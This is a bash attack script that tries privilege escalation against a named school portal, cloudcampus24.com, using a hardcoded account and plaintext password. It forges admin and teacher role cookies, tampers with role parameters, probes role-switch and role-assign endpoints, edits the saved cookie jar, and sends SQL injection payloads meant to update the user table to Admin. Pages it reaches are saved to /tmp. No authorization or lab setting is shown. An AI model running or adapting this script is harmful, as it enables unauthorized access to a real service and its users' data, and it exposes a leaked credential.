#!/bin/bash
# Privilege Escalation - Role Manipulation Attempts

BASE_URL="https://portal.cloudcampus24.com"
LOGIN_URL="${BASE_URL}/UserAuth/Login"
USERNAME="DHA570292@dcc"
PASSWORD="Byazid129"
COOKIE_FILE="/tmp/priv_esc_cookies.txt"

GREEN='\033[0;32m'
YELLOW='\033[1;33m'
RED='\033[0;31m'
CYAN='\033[0;36m'
NC='\033[0m'

echo "================================================================================"
printf "${CYAN}Privilege Escalation - Role Manipulation Attack${NC}\n"
echo "================================================================================"
echo ""

# Step 1: Login and capture all cookies/session data
printf "${YELLOW}[STEP 1] Establishing Session & Analyzing Cookies${NC}\n"
echo "================================================================================"
echo ""

# Get login page and CSRF token
csrf=$(curl -s -k --cookie-jar "$COOKIE_FILE" "${LOGIN_URL}" | \
    grep -o '__RequestVerificationToken.*value="[^"]*"' | grep -o 'value="[^"]*"' | cut -d'"' -f2)

printf "${GREEN}[+] CSRF Token: ${csrf:0:30}...${NC}\n"

# Login and capture all headers/cookies
response=$(curl -s -i -k -L \
    -X POST \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -d "UserName=${USERNAME}&Password=${PASSWORD}&__RequestVerificationToken=${csrf}" \
    --cookie-jar "$COOKIE_FILE" \
    --cookie "$COOKIE_FILE" \
    "${LOGIN_URL}")

printf "${GREEN}[+] Login successful${NC}\n"
echo ""

# Analyze cookies
printf "${YELLOW}[*] Analyzing session cookies:${NC}\n"
cat "$COOKIE_FILE" | grep -v "^#" | grep -v "^$"
echo ""

# Extract cookie values for analysis
session_cookie=$(grep "ASP.NET_SessionId" "$COOKIE_FILE" | awk '{print $7}')
auth_cookie=$(grep ".ASPXAUTH" "$COOKIE_FILE" 2>/dev/null | awk '{print $7}')

if [ -n "$session_cookie" ]; then
    printf "${CYAN}[*] Session ID: $session_cookie${NC}\n"
fi

if [ -n "$auth_cookie" ]; then
    printf "${CYAN}[*] Auth Cookie: ${auth_cookie:0:50}...${NC}\n"
    
    # Try to decode if base64
    decoded=$(echo "$auth_cookie" | base64 -d 2>/dev/null)
    if [ $? -eq 0 ]; then
        printf "${CYAN}[*] Decoded (partial): ${decoded:0:100}${NC}\n"
    fi
fi

echo ""

# Step 2: Try role manipulation via cookies
printf "${YELLOW}[STEP 2] Attempting Cookie Manipulation${NC}\n"
echo "================================================================================"
echo ""

# Test 1: Add admin role cookie
printf "${YELLOW}[*] Test 1: Adding 'Role=Admin' cookie${NC}\n"

curl -s -k \
    --cookie "$COOKIE_FILE" \
    --cookie "Role=Admin" \
    --cookie "UserRole=Admin" \
    --cookie "IsAdmin=true" \
    --cookie "RoleId=1" \
    "${BASE_URL}/Admin" > /tmp/admin_with_role_cookie.html

if grep -qi "admin\|dashboard\|management" /tmp/admin_with_role_cookie.html | grep -qvi "login\|error\|not found"; then
    printf "${GREEN}[+] SUCCESS! Admin access with role cookie!${NC}\n"
    cat /tmp/admin_with_role_cookie.html | head -30
else
    printf "${RED}[-] Failed${NC}\n"
fi

echo ""

# Test 2: Modify session data
printf "${YELLOW}[*] Test 2: Testing with modified session parameters${NC}\n"

for endpoint in "/Admin" "/Administration" "/UserManagement" "/Admin/Users"; do
    response=$(curl -s -k -w "\n%{http_code}" \
        --cookie "$COOKIE_FILE" \
        --cookie "IsAdmin=1" \
        --cookie "Role=Administrator" \
        "${BASE_URL}${endpoint}")
    
    status=$(echo "$response" | tail -1)
    if [ "$status" = "200" ]; then
        printf "${GREEN}[+] Accessible: ${endpoint} with admin cookie${NC}\n"
        content=$(echo "$response" | head -n -1)
        echo "$content" > "/tmp/admin_access_${endpoint//\//_}.html"
    fi
done

echo ""

# Step 3: Parameter manipulation
printf "${YELLOW}[STEP 3] Parameter-Based Privilege Escalation${NC}\n"
echo "================================================================================"
echo ""

# Try accessing endpoints with role parameters
role_params=(
    "?role=admin"
    "?role=administrator"
    "?role=teacher"
    "?isAdmin=true"
    "?userRole=Admin"
    "?roleId=1"
    "?privilege=admin"
)

printf "${YELLOW}[*] Testing parameter-based escalation${NC}\n"

for param in "${role_params[@]}"; do
    response=$(curl -s -k --cookie "$COOKIE_FILE" "${BASE_URL}/${param}")
    
    if echo "$response" | grep -qi "admin.*panel\|management\|users.*list" | grep -qvi "error\|not found"; then
        printf "${GREEN}[+] Possible access with: ${param}${NC}\n"
        echo "$response" | head -20
        echo ""
    fi
done

echo ""

# Step 4: Try to switch roles via account switching
printf "${YELLOW}[STEP 4] Testing Account/Role Switching Features${NC}\n"
echo "================================================================================"
echo ""

# Look for role switching functionality
printf "${YELLOW}[*] Searching for role switch endpoints${NC}\n"

switch_endpoints=(
    "/Home/SetClient?ClientId=24&StudentId=1"
    "/Home/SwitchRole?role=admin"
    "/User/SwitchRole?role=Admin"
    "/Account/SwitchRole"
    "/Profile/ChangeRole"
    "/api/user/role"
    "/api/account/role"
)

for endpoint in "${switch_endpoints[@]}"; do
    response=$(curl -s -k -X POST \
        --cookie "$COOKIE_FILE" \
        -H "Content-Type: application/json" \
        -d '{"role":"Admin"}' \
        "${BASE_URL}${endpoint}")
    
    if echo "$response" | grep -qi "success\|admin\|redirect"; then
        printf "${GREEN}[+] Potential role switch at: ${endpoint}${NC}\n"
        echo "$response"
        echo ""
    fi
done

echo ""

# Step 5: Try SQL injection in role/profile fields
printf "${YELLOW}[STEP 5] SQL Injection in Profile/Role Fields${NC}\n"
echo "================================================================================"
echo ""

printf "${YELLOW}[*] Testing SQL injection to modify role${NC}\n"

# Try updating profile with SQL injection
sql_payloads=(
    "'; UPDATE AspNetUsers SET Role='Admin' WHERE UserName='${USERNAME}'--"
    "'; UPDATE Users SET IsAdmin=1 WHERE UserName='${USERNAME}'--"
    "' OR 1=1; UPDATE AspNetUsers SET Role='Admin'--"
)

for payload in "${sql_payloads[@]}"; do
    printf "${YELLOW}[*] Testing payload: ${payload:0:50}...${NC}\n"
    
    # Try in various profile update fields
    curl -s -k -X POST \
        --cookie "$COOKIE_FILE" \
        -d "Name=${payload}&__RequestVerificationToken=${csrf}" \
        "${BASE_URL}/UserProfile/Update" > /dev/null 2>&1
done

# Check if role changed
printf "${YELLOW}[*] Checking if role was modified...${NC}\n"
dashboard=$(curl -s -k --cookie "$COOKIE_FILE" "${BASE_URL}/")

if echo "$dashboard" | grep -qi "admin.*menu\|administration\|manage.*users"; then
    printf "${GREEN}[+] ROLE ESCALATION SUCCESSFUL!${NC}\n"
    echo "$dashboard" | grep -Ei "admin|administration" | head -10
else
    printf "${RED}[-] Role unchanged${NC}\n"
fi

echo ""

# Step 6: Direct database manipulation attempts
printf "${YELLOW}[STEP 6] Testing Direct Role Assignment Endpoints${NC}\n"
echo "================================================================================"
echo ""

# Try to assign admin role directly
printf "${YELLOW}[*] Attempting direct role assignment${NC}\n"

role_assign_attempts=(
    "/api/user/assignrole"
    "/api/account/setrole"
    "/User/SetRole"
    "/Administration/AssignRole"
)

for endpoint in "${role_assign_attempts[@]}"; do
    response=$(curl -s -k -X POST \
        --cookie "$COOKIE_FILE" \
        -H "Content-Type: application/json" \
        -d "{\"userId\":\"${USERNAME}\",\"role\":\"Admin\"}" \
        "${BASE_URL}${endpoint}")
    
    if echo "$response" | grep -qi "success\|assigned"; then
        printf "${GREEN}[+] Role assignment response: ${NC}\n"
        echo "$response"
        echo ""
    fi
done

echo ""

# Step 7: Session fixation/hijacking attempts
printf "${YELLOW}[STEP 7] Testing Session Manipulation${NC}\n"
echo "================================================================================"
echo ""

printf "${YELLOW}[*] Attempting to inject admin session data${NC}\n"

# Get current session and try to modify it
cp "$COOKIE_FILE" "${COOKIE_FILE}.backup"

# Try to add admin indicators to session
echo -e ".cloudcampus24.com\tTRUE\t/\tTRUE\t0\tIsAdmin\ttrue" >> "$COOKIE_FILE"
echo -e ".cloudcampus24.com\tTRUE\t/\tTRUE\t0\tRole\tAdministrator" >> "$COOKIE_FILE"
echo -e ".cloudcampus24.com\tTRUE\t/\tTRUE\t0\tUserRole\tAdmin" >> "$COOKIE_FILE"

# Test admin access with modified cookies
response=$(curl -s -k --cookie "$COOKIE_FILE" "${BASE_URL}/Admin")

if echo "$response" | grep -qi "admin.*dashboard\|user.*management" | grep -qvi "login\|error"; then
    printf "${GREEN}[+] SUCCESS! Admin access achieved!${NC}\n"
    echo "$response" | head -50
    echo "$response" > /tmp/admin_access_success.html
else
    printf "${RED}[-] Failed to gain admin access${NC}\n"
fi

# Restore backup
mv "${COOKIE_FILE}.backup" "$COOKIE_FILE"

echo ""

# Step 8: Test with teacher role
printf "${YELLOW}[STEP 8] Testing Teacher Role Escalation${NC}\n"
echo "================================================================================"
echo ""

printf "${YELLOW}[*] Attempting to access teacher endpoints${NC}\n"

teacher_endpoints=(
    "/Teacher"
    "/Teacher/Dashboard"
    "/Teacher/Students"
    "/Staff"
    "/Staff/Dashboard"
)

for endpoint in "${teacher_endpoints[@]}"; do
    response=$(curl -s -k -w "\n%{http_code}" \
        --cookie "$COOKIE_FILE" \
        --cookie "Role=Teacher" \
        --cookie "IsTeacher=true" \
        "${BASE_URL}${endpoint}")
    
    status=$(echo "$response" | tail -1)
    
    if [ "$status" = "200" ]; then
        printf "${GREEN}[+] Accessible: ${endpoint}${NC}\n"
        content=$(echo "$response" | head -n -1)
        
        if echo "$content" | grep -qi "teacher\|staff\|students" | grep -qvi "login\|error"; then
            printf "${GREEN}    [!] Contains teacher functionality!${NC}\n"
            echo "$content" > "/tmp/teacher_${endpoint//\//_}.html"
        fi
    elif [ "$status" = "302" ]; then
        printf "${YELLOW}[~] Redirect: ${endpoint}${NC}\n"
    else
        printf "${RED}[-] Blocked: ${endpoint} (${status})${NC}\n"
    fi
done

echo ""
echo "================================================================================"
printf "${CYAN}Privilege Escalation Testing Complete${NC}\n"
echo "================================================================================"
